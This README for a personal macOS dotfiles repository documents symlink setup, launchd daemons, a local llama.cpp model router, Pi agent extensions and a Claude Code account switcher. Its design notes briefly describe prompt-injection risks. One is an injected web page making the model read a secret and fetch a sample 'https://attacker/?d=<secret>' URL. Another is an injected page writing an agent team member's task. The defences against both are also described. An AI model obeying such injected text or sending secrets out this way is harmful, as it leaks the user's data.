# Dotfiles

macOS configuration, kept in one place and applied by symlink.

Everything here is the real file; what lives in `$HOME` points back at it. Edit
in the repo, and the change is live - no copying step, no drift between the two.

## Applying it

```bash
./_setup.sh
```

Runs every domain. Name one or more to run just those, which is the quicker
loop when you have changed a single thing:

```bash
./_setup.sh claude
```

Setup is idempotent and quiet, so **a run that prints nothing found everything
already in place**. Output means something actually changed. It is safe to run
whenever; it repairs a missing or misdirected symlink rather than complaining.

## Layout

| Path | What it holds |
|---|---|
| `_setup.sh` | Entry point. Dispatches to the domains. |
| `CLAUDE.md` | Context for an agent working in this repo - the rules, not the reasons. |
| `_setup/` | One script per domain, plus `lib.sh`. |
| `bin/` | Commands, linked into `~/Bin` (already on `PATH`). |
| `config/` | Linked wholesale to `~/.config`. |
| `launchdaemons/` | Root launchd daemons. Copied into `/Library`, never linked. |
| `launchagents/` | User launchd agents. Copied into `~/Library/LaunchAgents`, never linked. |
| `claude/` | Claude Code: the operator context (`operator.md`) and the status line. |
| `claude/kubgus/` | The `kubgus` plugin - output style, skills, MCP servers. |
| `.archive/` | Retired files at their old paths. Tracked, never loaded. |
| `pi/` | Pi agent config, its extensions, and the SearXNG that `web_search` uses. |
| `zprofile` | Linked to `~/.zprofile`. |

## Domains

Each is a script in `_setup/`, runnable on its own:

- **`config`** - `~/.config`
- **`shell`** - `~/.zprofile`, and everything in `bin/`
- **`claude`** - Claude Code status line
- **`pi`** - Pi agent config
- **`launchdaemons`** - the `nosleep` watchdog; asks for a password when it installs
- **`launchagents`** - the llama.cpp router that serves local models

`_setup/lib.sh` holds `link_file`, the one helper every domain needs. A helper
used by a single domain belongs in that domain's script rather than here.

## Things that are not obvious

**`launchdaemons/` is copied, not linked.** `pmset disablesleep` is stored on disk and
has no owner, so a `nosleep` that is killed or lost to a panic leaves it set, with
nothing watching heat or charge. A frozen one is the same. `nosleep` therefore
writes a heartbeat on every tick, and a root daemon checks it at startup and every
minute and enables sleep when it is over 60 seconds old. The daemon is outside
`nosleep` because nothing inside it survives a restart. It is a root-owned copy
because a link would let anything running as the user edit what root runs, with no
password. So an edit in `launchdaemons/` is not live until
`./_setup.sh launchdaemons` runs. It also undoes a `pmset disablesleep 1` set by hand.
Three risks remain, accepted on 2026-12-16 and 2026-12-17. In a bag, moderate heat
has no time limit, and thermal pressure is not the battery's temperature. Malware
already running as the user can still reach root through `nosleep`, which the user
can edit and root runs. A run killed with the lid shut leaves Low Power Mode on for
battery, and the next run saves that as the setting to restore.

**`launchagents/` is copied too, so an edit there is not live.** The agents run as
the user, so a link would be safe, but launchd may skip a symlinked plist at login.
After an edit in `launchagents/`, run `./_setup.sh launchagents`: it installs the new
copy and reloads the agent. The llama.cpp router's presets are a different case.
They are read by the router, not by launchd, so an edit to
`~/.config/llama.cpp/models.ini` needs only a restart of the agent:
`launchctl kickstart -k gui/$(id -u)/com.kubgus.llama-server`. Not
`llama service restart`: it starts a new router outside launchd, which then
no longer restarts it after a crash.

**`nosleep` does not know about an external display.** With a display, power and a
closed lid, macOS stays awake for desk use without `nosleep`. A lid close under
`nosleep` still turns every display off and locks the screen, which ends that use.
So stop `nosleep` before you connect a display. `system_profiler
SPDisplaysDataType` takes 0.24 s and marks the built-in display
`spdisplays_internal`, so a check on each lid close would be cheap. `ioreg` is no
use: it reports `"external" = Yes` with no display connected.

**`whereami` compiles itself into an app.** `nosleep` logs the location with it.
Location Services shows its dialog only for a program inside an app bundle: for a
`swift` script or a bare binary, even one with an embedded Info.plist,
`CoreLocationAgent` logs `client bundle is NULL. Skip showing AuthPrompt` and the
request never gets an answer. `whereami` therefore holds its Swift and Info.plist
as text, and builds `~/.cache/whereami/whereami.app` from them on the first run and
after an edit. The permission belongs to the bundle ID, so a rebuild keeps it. A
Mac has no GPS: CoreLocation places it by nearby Wi-Fi, so with Wi-Fi off or no
internet the log says the location is unknown.

**`musicremote` opens a port to the network while it runs.** Every request needs
the token that its printed link carries in the `#` fragment, and the API takes only
a fixed list of validated actions, so whoever has the link can steer Music and
nothing else. To play on from a tapped track it fills the playlist "Music Remote"
in the folder "Tools", which iCloud syncs: Music cannot keep one playlist out of
the sync, and scripts cannot reach Up Next. Accepted on 2026-12-17. The Apple
Music search sends each term from the Mac to Apple's iTunes Search API, and a
result plays only through the shortcut "Music Remote", built by hand in
Shortcuts: no script interface reaches the catalog. Accepted on 2026-12-18. The
script's docstring holds the full threat model and the shortcut's input.

**`config/` is opt-in.** `.gitignore` ignores `config/*` and whitelists the
directories worth keeping. `~/.config` is one symlink to the whole directory,
so anything not whitelisted still works locally, it just isn't tracked.

**Rex themes are imported, not linked.** Rex has no theme setting in `init.lua`;
it copies an imported theme into its own app data. `config/rex/themes/` keeps the
source files in Ghostty format, so a new machine can import them again - through
Settings > Theme > Import, or `rex do client.theme.import path=<file>` once Remote
Control is on. `nightfly` is the upstream extra from `bluz71/vim-nightfly-colors`,
unchanged, so the terminal matches the Neovim colorscheme.

**The cursor does not blink, and Rex holds that too.** `rex.set` knows only
server settings, so the cursor lives in the app's own preferences: Settings >
cursor blink speed > Off, or `rex do client.setting.terminal.cursor.blink
value=off` once Remote Control is on. Neovim keeps `guicursor = ""` so the
terminal's steady cursor shows through, in the shell and in Neovim alike.

**`~/.claude` and `~/.pi/agent` are linked file by file.** Both are mostly
session state, telemetry and caches. Only the portable files are tracked;
`auth.json`, `sessions/` and `npm/` stay machine-local. The one directory
linked whole is `~/.pi/agent/extensions`, because everything in it is ours.

**Pi has no `models.json`.** Local models run on Homebrew's llama.cpp router,
and Pi's built-in `llama.cpp` provider lists the router's presets, so each
model is configured once, in `~/.config/llama.cpp/models.ini`. That file is
tracked, but the weights are not: its absolute paths expect each model in
`~/.local/share/llama.cpp/models/<repo>/`, downloaded on each machine. The
rest of `config/llama.cpp/` is the router's runtime state and stays ignored.
`zprofile` sets `LLAMA_BASE_URL`, because the provider stays empty without a
URL.

**Qwen4 gets 64k of context from a `q8_0` KV cache.** On the 24 GB M4,
`llama-fit-params` puts 64k at `q8_0` at about the GPU memory of 32k at the
default `f16`, so the larger window costs little extra.

**Pi runs codemode only** (`codemode.mode: "only"`). The model is offered one
tool and reaches the others from a script, so what enters the context is what
the script returns. Prompt processing is the slow step on a local model.

**Pi's global context is `AGENTS.md`, not `APPEND_SYSTEM.md`.** A project's
`APPEND_SYSTEM.md` replaces the global one; context files add up. Every session
pays for its tokens on a local model, so keep it to a few lines.

**Pi's web search is a local extension, not a package.** The model runs on the
router, which has no provider-side search, so `web_search` queries a SearXNG
container (`pi/searxng/`) and `web_fetch` reads pages. `web_fetch` takes URLs
from the model, so every hop must resolve to a public address, checked at
connect time - a page cannot point it at `localhost` or the LAN. Pi does not
ask before a tool call, so an injected page could make the model read a secret
and fetch `https://attacker/?d=<secret>`. `web_fetch` therefore asks before it
reads any URL that the user did not type and `web_search` did not return.
Start SearXNG with `docker compose -f pi/searxng/compose.yaml up -d`; its
secret lives in an untracked `.env` that `./_setup.sh pi` generates. Docker
Desktop's VM competes with the model for memory, so keep its limit low.

**Pi asks when told to: `/ask <task>`.** The `ask` extension gives the model an
`ask` tool for questions, and `/ask` is the user's signal to use it before any work
starts. The signal travels in the user's message, not in the system prompt or the
tool list, because a change there makes a local model process the whole prompt
again. `/ask` is a prompt template with an `input` hook in front: a template alone
flattens a multi-line task, and a registered command would drop its images and
make `web_fetch` distrust the URLs in it.

**Pi's agent teams are Claude Code sessions in Rex tabs.** The `agent-teams`
extension lets a local model start a named team, hand it the task, relay messages
and read each member's screen. Members start through `claudeswitch last --mode
operator`, so they run as the last picked account and count against its limits. Pi
does not ask before it starts one, so an injected page could write a member's task:
what the member then does unasked is up to Claude Code's own permission mode. Pi
never types into a member's dialog, because the enter would pick "Yes". The state
is in `~/.pi/agent/agent-teams/`, machine-local. In a folder that Claude Code does
not trust yet, `team_create` gives up and returns the dialog: run `claudeswitch`
there once and accept it. The steps to add a provider are in `lib/providers.ts`.

**Each team member has its own model and effort.** `team_create` requires both
and has no default, so the orchestrating model has to decide per member, from the
member's goal. Name them in the request to decide yourself. A model is `haiku`,
`sonnet`, `opus`, `fable` or a full name; an effort is `low`, `medium`, `high`,
`xhigh` or `max`, and Claude Code lowers a level the model lacks to the highest it
has. A `CLAUDE_CODE_EFFORT_LEVEL` in the member's environment wins over the
choice. `/teams` shows both as columns, a full model name without its `claude-`
prefix. They are what the member started with: `/model` or `/effort` typed in its
tab does not show there, and pi changes them only by stopping the member and
starting a new one. `-` marks a team started before pi recorded them. What the
orchestrator is told lives in the tool definitions under `tools/`, not in
`AGENTS.md`, so it loads only with the extension.

The orchestrator has `team_create`, `team_status`, `team_send` and `team_stop`;
`/teams` is your own live view of the same members, and escape closes it.

**`settings.json` is deliberately not tracked.** Claude Code owns that file and
rewrites it in place - `/config`, `/model`, `/effort` and `/output-style` all write
to it, and an atomic write replaces a symlink with a real file rather than following
it. Tracking it cost a `clean` filter to hide the session state, a `.gitattributes`
entry, per-clone filter registration because git will not read filter definitions
out of the repository that ships them, and a link that broke silently every time
`/config` ran - after which the repo and the live file drifted with nothing to
signal it. That drift is what the filter was really hiding.

The settings are a handful of preferences and a few clicks to restore, so the repo
stopped having an opinion about them. What is worth keeping - the context file, the
status line script and the plugin - is linked individually, and Claude Code writes
to none of it.

**`claudeswitch` switches Claude Code accounts by moving `CLAUDE_CONFIG_DIR`.**
Claude Code derives its Keychain item from a hash of that path, so pointing the
variable at `~/.claude-accounts/<email>` is the entire account switch - no
logging out, no credential shuffling, and the script only ever reads the
Keychain. An account is named by its email and nothing else: the directory *is*
the address, the account list *is* what is in `~/.claude-accounts/`, and the
name on screen is read live from the account's own `.claude.json`, so there is
no second name to keep in step. `claudeswitch add kubo@example.com` creates one
and signs it in - the address has to be known up front, because renaming the
directory afterwards would orphan the credentials keyed on it. The accounts
are machine-local and untracked; this repo holds the command, not the logins.
The status line names the live account by the initials of its display name, and
reads `CLAUDE_CONFIG_DIR` to find it exactly as `claudeswitch` sets it, so the
two cannot drift apart.

**The switch is meant not to be felt, which is a denylist, not an allowlist.**
Every entry in `~/.claude` is symlinked into each account except the few that
cannot be shared, so transcripts, prompt history, file history, agents, skills,
plugins, running sessions and background jobs are one set of files - and
whatever a future Claude Code writes there is shared too, without
`claudeswitch` needing to be taught about it. What stays per account: `daemon*`
(a lock naming a live process, one per config dir), `policy-limits.json` and
`remote-settings.json` (fetched from whichever org the account is in),
`telemetry/`, `ide/` and `backups/`. The linking runs before every launch, so
there is nothing to remember; `claudeswitch link` just does it on demand.
`~/.claude.json` is the exception that cannot be symlinked, holding identity
next to every preference - it is merged key by key instead, pulled in before a
session and pushed back after, with `oauthAccount` and the org-scoped caches
left where they are. Two accounts running at once means last writer wins, which
is already true of that file between concurrent sessions of one account.

**`.archive/` keeps retired config, tracked but loaded by nothing.** Each file
sits at its old path under `.archive/`, so restoring it is one `git mv` back.
It holds the kubgus plugin's notification hooks: a `Stop` and a
`PermissionRequest` hook that played a system sound and rang the terminal bell.
They are retired, not deleted, because the tty resolution in `notify.sh` took
work to get right and is worth having if a bell ever comes back.

**Everything personal is chosen per session.** A `claudeswitch` session starts
in kubgus mode: `operator.md`, the `kubgus` plugin and the claude.ai connectors.
Tab, `→` or `l` (Shift-Tab, `←` or `h` back) in the picker cycles the mode for
that one launch:

- **clean** sets `ENABLE_CLAUDEAI_MCP_SERVERS=false` and nothing else. nvim's
  `<leader>gM` runs it headless through `last`, one Haiku call per file whose
  diff is opened from the list, to describe its quickfix row: a one-line summary
  of a diff uses none of `operator.md`, and each call pays for whatever context
  it loads. Each call sends the file's full diff to Anthropic, so a secret in a
  tracked file goes too, and the calls count against the last picked account's
  usage limits. Both accepted on 2026-12-08. A description is cached for 30 days
  in `~/.cache/nvim/kubgus-descriptions`, named by a hash of the model, effort,
  prompt and diff, so an unchanged diff costs one call and nothing needs
  invalidating.
  `<leader>gC` runs it the same way, one call per press, to insert a commit
  message for the staged changes. It sends the full staged diff, the last 15
  commit messages and the root `CLAUDE.md`, `AGENTS.md` and `CONTRIBUTING.md`,
  so a staged secret goes too, accepted on 2026-12-16.
  It reads those files itself and passes `--safe-mode`, because `claude` loaded
  no `CLAUDE.md` in some folders. The request goes on stdin alone: `claude` puts
  stdin after the `--print` text, and Haiku dropped the Conventional Commits
  fallback unless it came after the diff.
- **kubgus** adds `--plugin-dir claude/kubgus`, `--append-system-prompt-file
  claude/operator.md` and `--settings` naming the output style, and leaves the
  connectors on.
- **caveman** is clean plus `--plugin-dir ~/Sources/caveman`, a clone of
  [JuliusBrussee/caveman](https://github.com/JuliusBrussee/caveman) pinned by
  hand like the MCP servers there. It is exclusive of kubgus because both
  shape the reply. Its hooks write state to `~/.claude/.caveman-*` and read
  `~/.config/caveman`, which `.gitignore` already leaves untracked.
- **operator** adds only `--append-system-prompt-file claude/operator.md`. It is
  not in the picker: `claudeswitch last --mode operator -- <claude args>` runs
  it headless as the last picked account, for nvim's 99 plugin. Each 99 request
  is a fresh `claude --print`, so the plugin's hooks, skills and connectors
  would load again per request for nothing a one-shot edit uses. `last`
  forwards SIGTERM to `claude`, so cancelling a request in nvim stops the
  process that edits files rather than orphaning it.

The reason is context cost. The operator context, the output style, every skill
description and every connector's tool names ride in every turn of every
session, so a session that needs none of them starts clean or caveman instead.
kubgus is the default because most sessions are his own work. Plain `claude`,
outside `claudeswitch`, is clean, except that it keeps the connectors.

Three things follow from it:

- **`outputStyle` is not in `settings.json`.** The style lives in the plugin, so
  a clean session would name a style that does not exist. The flag sets it
  only when the plugin is there.
- **`operator.md` goes into the system prompt, not `~/.claude/CLAUDE.md`.** A
  plugin cannot carry a context file. A plugin `SessionStart` hook could print
  it - caveman works that way - but the system prompt is the stronger slot and
  needs no hook.
- **Figma is off in every mode.** The Figma plugin stays installed but disabled
  in `settings.json`; its skill descriptions and server cost context in sessions
  that never touch a design. Enable it in `/plugin` for the work that needs it,
  and disable it again after - that toggle is global, not per session.

**The plugin is read in place, not installed.** `--plugin-dir` loads the
directory as it is, so an edit here is live in the next session with no
install, no version bump and no cache. Installing it from a marketplace
instead - which is the obvious-looking route - copies the plugin into
`~/.claude/plugins/cache/<marketplace>/<plugin>/<version>/` and then reads only
that copy. `install` and `update` both no-op on an unchanged version, so edits
stay invisible with no warning that they are being ignored.

**Nothing is ever pruned.** Setup creates and repairs symlinks but never
removes them. Delete something from `bin/` and its link in `~/Bin` is left
dangling; clean it up by hand.

## Adding to it

- **A new command** - drop it in `bin/` and run `./_setup.sh shell`. The domain
  globs the directory, so there is no list to update.
- **A new domain** - add `_setup/<name>.sh`, source `lib.sh`, make it
  executable. `_setup.sh` finds it by globbing; nothing else needs editing.
- **A new config directory** - whitelist it in `.gitignore` under `config/`.
- **A new skill, or an edit to the plugin** - work directly in
  `claude/kubgus/`. It is read in place, so there is nothing to reinstall.

Shell scripts here should be `shellcheck`-clean, and start with
`set -euo pipefail` unless there is a reason not to. Check them with:

```bash
shellcheck -x _setup.sh _setup/*.sh claude/*.sh launchdaemons/nosleep-watchdog $(grep -l '^#!/bin/' bin/*)
```

`bin/claudeswitch` is Python rather than shell - it needs JSON, HTTPS, Unicode
normalisation and a handful of concurrent requests, which is more than shell
should be asked to carry. `bin/search` is Python too, run through `uv`: it stops
its walk at every git repository, and `find` can only learn that a directory
holds `.git` by starting a process per directory. The `grep` picks the shell
scripts out of `bin/`, so neither reaches `shellcheck`.

## Keeping this current

This file is part of the repo, not a snapshot of it. When the layout changes,
a domain is added, or something acquires a non-obvious reason for being the way
it is, update the relevant section in the same commit. The sections above are
worth having only while they still describe what is actually here.
